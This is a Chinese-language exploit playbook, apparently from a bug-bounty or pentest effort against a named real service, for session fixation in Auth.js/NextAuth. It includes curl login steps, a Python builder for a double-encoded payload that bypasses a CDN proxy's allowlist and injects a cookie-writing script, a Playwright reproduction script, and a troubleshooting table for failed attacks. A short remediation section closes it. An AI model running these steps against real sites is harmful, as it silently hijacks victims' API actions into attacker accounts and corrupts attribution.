# Auth.js / NextAuth 会话固定：父域 + 更长 Path 的同名 session-token 覆盖受害者会话

## 0. 一句话

`authjs.session-token` 没有 `__Host-` 前缀 ⇒ 任意 `*.apex` 子域起源可用
`document.cookie='authjs.session-token=<ATTACKER>;Domain=.apex;Path=/api'` 写入一条**非 HttpOnly、父域、Path 更长**的同名 cookie。
浏览器把 Path 更长的 cookie 排在 `Cookie` 头前面（RFC 6265 §5.4），而 Auth.js 只读**第一条**同名 cookie，
于是受害者浏览器里自己那份 `Path=/` 的 host-only 会话被完全遮蔽 —— 它对 `/api/*` 的每个请求都以攻击者账号执行。

> 与本靶标其它条目的关系（别写重复）：
> - 子域 origin 脚本执行 / `Domain=.apex` cookie 注入：`dexscreener-cdn-fetch-contenttype-passthrough-sameorigin-scr`（那条明确"CORS 阻断，未构成会话劫持"）
> - **本条**：不读 cookie，而是**写同名 cookie 覆盖身份**，把上一条的阴性边界推翻为"会话固定成立"
> - CMS `/api/v2/*` 认证写面（任意自注册会话即可 DELETE）：`dexscreener-cms-apiv2-tokens-delete-lowpriv-session-no-role`

## 1. 前置条件（三条缺一不可）

1. **攻击者有一个合法会话**：目标 CMS 的 Firebase 项目开放邮箱自助注册，Auth.js credentials provider 对任意自注册账号签发 `authjs.session-token`（JWE，约 1779B）。
2. **受害者访问过任一能在 `*.apex` origin 执行脚本的页面**。本例：`https://cdn.<apex>/fetch?src=https%3A%2F%2Fdd.<apex>.com%40<自控或回显主机>%2F...`
   —— userinfo 白名单绕过 + 上游 `text/html` 原样透传 + inline 脚本在 cdn 子域 origin 执行（必须**顶层导航**）。
   其它等价面：上传点返回 HTML/SVG、子域上的反射 XSS、被接管的第三方脚本。
3. **会话 cookie 名不带 `__Host-`/`__Secure-` 前缀**，且服务端只取第一条同名 cookie。
   名字在登录响应 `Set-Cookie` 里确认，别猜：Auth.js v5 默认 `authjs.session-token`，v4 为 `next-auth.session-token`。

不需要的东西：不需要受害者密码、不需要读 HttpOnly token、不需要 CSRF token（这些 `/api/*` 只认 cookie；本目标的 DELETE 实测也不需要 CSRF token）。

## 2. 判据速查（30 秒版）

| # | 动作 | 成立的样子 |
|---|---|---|
| 1 | 登录抓 `Set-Cookie` | 出现 `authjs.session-token=…; Path=/; HttpOnly`，**无** `__Host-` 前缀 |
| 2 | 父域子域跑 `document.cookie='authjs.session-token=<A>;Domain=.apex;Path=/api'` | `context.cookies()` 里出现 `{domain:.apex, path:/api, httpOnly:false}` |
| 3 | 同时存在受害者 `Path=/` 会话 B，打 `/api/auth/session` | 请求头两条同名 cookie，**A 在 B 前**；响应 `user.email` = A |
| 4 | 阴性对照：A 改成 `Path=/` 后创建 | 响应 `user.email` = B（证明是 Path 排序，不是缓存/随机） |

## 3. 步骤详解

### 3.1 拿攻击者会话（curl 直连，平台代理对这类站常 TLS EOF，务必 `--noproxy '*'`）

```bash
H=https://cms.<apex>
# ① CSRF token（同时拿到 csrf cookie）
curl -sS --noproxy '*' -c jarA.txt "$H/api/auth/csrf"
# → {"csrfToken":"<CSRF>"}

# ② credentials 登录（字段名按站点实际表单：email/password 或 username/password）
curl -sS --noproxy '*' -b jarA.txt -c jarA.txt -D login.hdr \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=<CSRF>" \
  --data-urlencode "email=<attacker@example.com>" \
  --data-urlencode "password=<REDACTED>" \
  --data-urlencode "callbackUrl=$H/" \
  "$H/api/auth/callback/credentials"
# → 302，Set-Cookie: authjs.session-token=<JWE_A>; Path=/; HttpOnly; SameSite=Lax

# ③ 确认会话归属
curl -sS --noproxy '*' -b jarA.txt "$H/api/auth/session"
# → {"user":{"email":"<attacker@example.com>","firebaseUID":"<A_UID>",...}}
```

### 3.2 在父域子域 origin 写入同名父域 cookie

拼 URL（双层编码，用脚本拼，别手写）：

```python
import urllib.parse
A = open("tokA.txt").read().strip()
js = ("document.cookie='authjs.session-token=%s;Domain=.<apex>;Path=/api';" % A)
payload = "<script>%s</script>" % js
inner = ("https://postman-echo.com/response-headers?Content-Type=text/html&x="
         + urllib.parse.quote(payload, safe=""))
src = "https://dd.<apex>.com@" + inner.split("://",1)[1]   # userinfo 白名单绕过
print("https://cdn.<apex>/fetch?src=" + urllib.parse.quote(src, safe=""))
```

请求（必须**顶层导航**，不能是 img/iframe/跨源 fetch）：

```
GET /fetch?src=https%3A%2F%2Fdd.%3Capex%3E.com%40postman-echo.com%2Fresponse-headers%3FContent-Type%3Dtext%2Fhtml%26x%3D%3Cscript%3Edocument.cookie%3D'authjs.session-token%3D%3CJWE_A%3E%3BDomain%3D.%3Capex%3E%3BPath%3D%2Fapi'%3C%2Fscript%3E HTTP/2
Host: cdn.<apex>
```

判定：响应 `200` + `content-type: text/html`，页面内脚本执行；`context.cookies()` 出现
`{name: authjs.session-token, domain: .<apex>, path: /api, httpOnly: false}`（注意是**非 HttpOnly**，与服务器下发的那条并存不冲突）。

### 3.3 受害者侧观察（决定性）

同一浏览器上下文：受害者先正常登录（host-only `authjs.session-token=<JWE_B>`, `domain=cms.<apex>`, `path=/`），
再被 3.2 注入。此时请求：

```
GET /api/auth/session HTTP/2
Host: cms.<apex>
Cookie: authjs.session-token=<JWE_A>; authjs.session-token=<JWE_B>; DS-Country=…; chakra-ui-color-mode=…
```

响应：

```
HTTP/2 200
{"user":{"email":"<attacker@example.com>","firebaseUID":"<A_UID>","firebaseToken":"eyJhbGciOiJSUzI1NiI..."}}
```

即受害者 B 的会话被完全遮蔽，服务端身份变成攻击者 A。

### 3.4 Playwright 复现骨架

```python
from playwright.sync_api import sync_playwright
A = open("tokA.txt").read().strip()
H = "https://cms.<apex>"
POISON = ("https://cdn.<apex>/fetch?src=" + POISON_Q)   # 3.2 生成

with sync_playwright() as p:
    b  = p.chromium.launch(headless=False)              # headful 最稳
    ctx = b.new_context(ignore_https_errors=True)
    # ① 受害者登录（表单或直接调 /api/auth/callback/credentials 后 Set-Cookie 落到 ctx）
    login_as_victim(ctx)
    before = ctx.cookies()
    # ② 顶层导航投毒页，脚本写父域 /api cookie
    ctx.new_page().goto(POISON, wait_until="domcontentloaded")
    after = ctx.cookies()   # 断言出现 domain=.<apex>, path=/api, httpOnly=False
    # ③ 触发受害者的 /api 调用，抓真实 Cookie 头
    pg = ctx.new_page()
    pg.on("request", lambda r: print(r.url, (r.headers or {}).get("cookie")) if "/api/" in r.url else None)
    print(pg.goto(H + "/api/auth/session").text())
    b.close()
```

## 4. 判据（缺一不可）

1. `context.cookies()` 中存在 `name=authjs.session-token, domain=.<apex>, path=/api`；
2. 受害者 `/api/*` 请求头的 `Cookie` 里两条同名值，**攻击者那条在前**；
3. `/api/auth/session` 返回攻击者的 `email`/`firebaseUID`，而不是受害者；
4. 阴性对照（4 条里任一条）能推翻误判：
   - A 改成 `Path=/` 且后创建 → 返回 B（证明是 Path 长度排序，不是缓存/BFCache/随机取值）；
   - 只放 A 不放 B → 仍返回 A（证明 Auth.js 接受来自其它子域的父域会话 cookie）；
   - 清掉 A 的 cookie → 恢复 B（证明 A 是唯一变量）。

## 5. 影响与局限（写报告时照抄边界，别夸大）

**影响**：受害者浏览器对 `cms.<apex>` 全部 `/api/*` 的调用（token 提交、审核状态、`DELETE /api/v2/*`、资料读取）都以攻击者账号执行；
受害者在 UI 上的操作被归属并落入攻击者账号，自身登录静默失效；若投毒发生在受害者登录之前，重新登录也不恢复。
本质是**强制登录 / 身份错位 + 归因污染**，配合无角色校验的写面可放大。

**局限（务必写明）**：
- 不能读取受害者 HttpOnly 会话值 → **不是凭据窃取型会话劫持**；
- 服务端响应的数据回给受害者浏览器（受害者看到的是攻击者账号的数据），因此也不是"攻击者实时接管受害者账号"；
- UI 文档路由可能仍在 Cloudflare Access 后面，但 `/api` 前缀本就免 Access，API 面照样生效。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| `document.cookie=` 写不进去 | cookie 名带 `__Host-` 前缀（禁止 Domain），或站点用的是 `__Secure-` 且你写了 `Domain` |
| 写进去了但服务端仍认受害者 | 服务端取**最后一条**同名 cookie；或缺 Path 排序（你写成 `Path=/` 与受害者同路径，后建者胜） |
| 响应 401 / 空 | 攻击者 token 已过期（JWE 有 exp），或 cookie 名拼错（`authjs.session-token` vs `next-auth.session-token` vs `__Secure-authjs.session-token`） |
| 受害者请求头里只有自己那条 | 投毒页不是**顶层导航**；或父域写成了 `Domain=cdn.<apex>`（host-only），没写 `.apex` |
| Path 写 `/api` 却不生效 | 目标 API 实际前缀不是 `/api`（看网络面板）；Path 必须与受害者请求路径**前缀匹配且更长** |
| 浏览器里 `document.cookie` 看不到刚写的值 | 正常：`Path=/api` 的 cookie 在 `/` 页面不可见，但仍会随 `/api/*` 请求发出——用 `context.cookies()` 或抓请求头判据 |
| 跨站 fetch 带不上 cookie | JS 写的 cookie 默认按 `SameSite=Lax` 处理；只能靠受害者自己页面内发起的同站请求，不要用第三方页面 `fetch` 验证 |
| Playwright 里一切正常、真人浏览器失败 | 检查 Chrome 版本的三方 cookie 策略与 UA；headful + 真实点击最接近实战 |

## 7. 修复要点（防守方）

1. 会话 cookie 改用 **`__Host-` 前缀**（如 `__Host-authjs.session-token`），强制 host-only + Path=/ + Secure，父域写入直接失效；
2. Auth.js 侧 `useSecureCookies: true` + 自定义 cookie 名加 `__Secure-`/`__Host-`；
3. 服务端解析会话时**拒绝** Cookie 头里同名多值（或取最后一个也不安全，应报错/取唯一）；
4. 把 API 与可执行第三方内容的子域放到**不同 registrable domain**；
5. `/fetch?src=` 类代理禁止透传上游 `Content-Type: text/html`（统一 `application/octet-stream` + `Content-Disposition: attachment` + `nosniff` + `CSP: default-src 'none'; sandbox`）。